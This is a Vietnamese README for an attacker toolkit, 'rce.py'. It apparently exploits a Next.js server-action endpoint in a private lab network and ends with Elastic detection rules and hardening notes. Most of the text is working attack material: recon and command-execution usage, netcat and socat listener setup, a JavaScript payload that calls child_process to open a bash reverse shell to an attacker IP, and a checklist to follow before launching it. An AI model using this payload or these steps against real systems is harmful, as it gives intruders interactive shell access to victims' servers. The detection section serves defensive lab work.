# rce.py — attacker toolkit all-in-one (recon / cmd / reverse-shell / es)

Tất cả 3 file trước (`attack.py`, `exploit-remote.py`, `remote-attack.py`) gộp thành
1 tool duy nhất, thêm **reverse shell mode** (thay cho filewrite exfil).

---

## Cách dùng

```bash
# 1. RECON — check app type / RSC hint trước khi khai thác
python rce.py --target http://10.1.50.20:4001/action --recon

# 2. RCE chạy 1 lệnh (stdout nằm server-side — không về mình)
python rce.py --target http://10.1.50.20:4001/action --cmd "id"

# 3. REVERSE SHELL — chiếm interactive shell về máy attacker
#   Terminal A (attacker): mở listener
#       nc -lvnp 4444
#   Terminal B (attacker): fire payload
#       python rce.py --target http://10.1.50.20:4001/action --shell 10.1.60.2:4444
#   → shell interactive sẽ hiện trong Terminal A

# 4. VERIFY ELASTIC
python rce.py --es --kw "__PWN_BEGIN__"
python rce.py --es --kw "__EXEC_CMD__"
```

---

## Reverse shell — chi tiết cách dùng

### Bước 1 — on attacker: mở listener

```bash
# Linux host
nc -lvnp 4444

# hoặc dùng socat (có pty, đẹp hơn)
socat -d -d TCP-LISTEN:4444,fork EXEC:pty,stderr

# Windows / PowerShell nc.exe
nc.exe -lvnp 4444
```

### Bước 2 — fire payload

```bash
python rce.py --target http://10.1.50.20:4001/action --shell 10.1.60.2:4444
```

Sau khi POST, trong Terminal A sẽ thấy:
```text
Connection from <victim-ip>
uid=33(www-data) gid=33(www-data)
whoami
www-data          # lệnh chạy trực tiếp!
```

### Bước 3 — verify trong Elastic

```bash
python rce.py --es --kw "__EXEC_CMD__"
# sẽ thấy: __EXEC_CMD__: bash -i >& /dev/tcp/10.1.60.2/4444 0>&1
```

---

## Các mode

| Mode | Flag | Mục đích |
|---|---|---|
| **Recon** | `--recon` | GET target, tìm Next.js hint, RSC hint |
| **RCE Cmd** | `--cmd "id"` | chạy 1 lệnh (stdout server-side) |
| **RCE Shell** | `--shell IP:PORT` | reverse shell — chiếm interactive shell |
| **ES Query** | `--es --kw "..."` | verify log trong Elastic |

## Cấu trúc payload — vẫn 5-field Flight như cũ

```javascript
// _prefix (field 4) chứa reverse shell code
(function(){
  var cp = process.mainModule.require('child_process');
  console.log('__EXEC_CMD__: bash -i >& /dev/tcp/10.1.60.2/4444 0>&1');
  try { cp.execSync('bash -i >& /dev/tcp/10.1.60.2/4444 0>&1',
    {encoding:'utf8', timeout:600000, shell:'/bin/bash'}); }
  catch(e) { console.log('rev shell err: '+e.message); }
})()//
```

`execSync` với shell binary `/bin/bash` sẽ thực thi bash TCP redirect syntax —
victim mở socket về attacker và gắn bash stdin/stdout vào.
`timeout: 600000` = 10 phút để shell còn sống.

## Thực chiến checklist trước khi fire reverse shell

| Bước | Làm gì |
|---|---|
| 1 | Mở listener `nc -lvnp 4444` trên máy attacker |
| 2 | Mở firewall inbound cho port đó (Linux: `ufw allow 4444`) |
| 3 | Kiểm tra victim có thể connect về attacker (`ping attacker-ip`) |
| 4 | `python rce.py --target ... --shell ATTACKER_IP:4444` |
| 5 | Trong listener: gõ lệnh để shell hoạt động interactive |

## Detection — Elastic

```text
# Rule T8 (suspicious command execution) sẽ catch:
message: "EXECVE" and message: "/bin/bash" and message: "10.1.60.2"
# hoặc
process.path: "/bin/bash" and process.parent.path: "/usr/bin/node"
```

→ RCE sinh bash process, có parent = node, kết nối tới attacker IP.
Elastic Security → Alerts sẽ catch trong 5m interval.

## Bổ sung khuyến nghị cho lab

| Mục | Cách làm | Giá trị |
|---|---|---|
| Log command | `auditd` + rule `cmd-log` | ✅ đã setup |
| Log process tree | Elastic Defend (cần license) | cần upgrade |
| Shell detection | Rule T8 (đã cài) | ✅ đã cài |
| Alert real-time | Kibana Security Rules | ✅ đã cài |
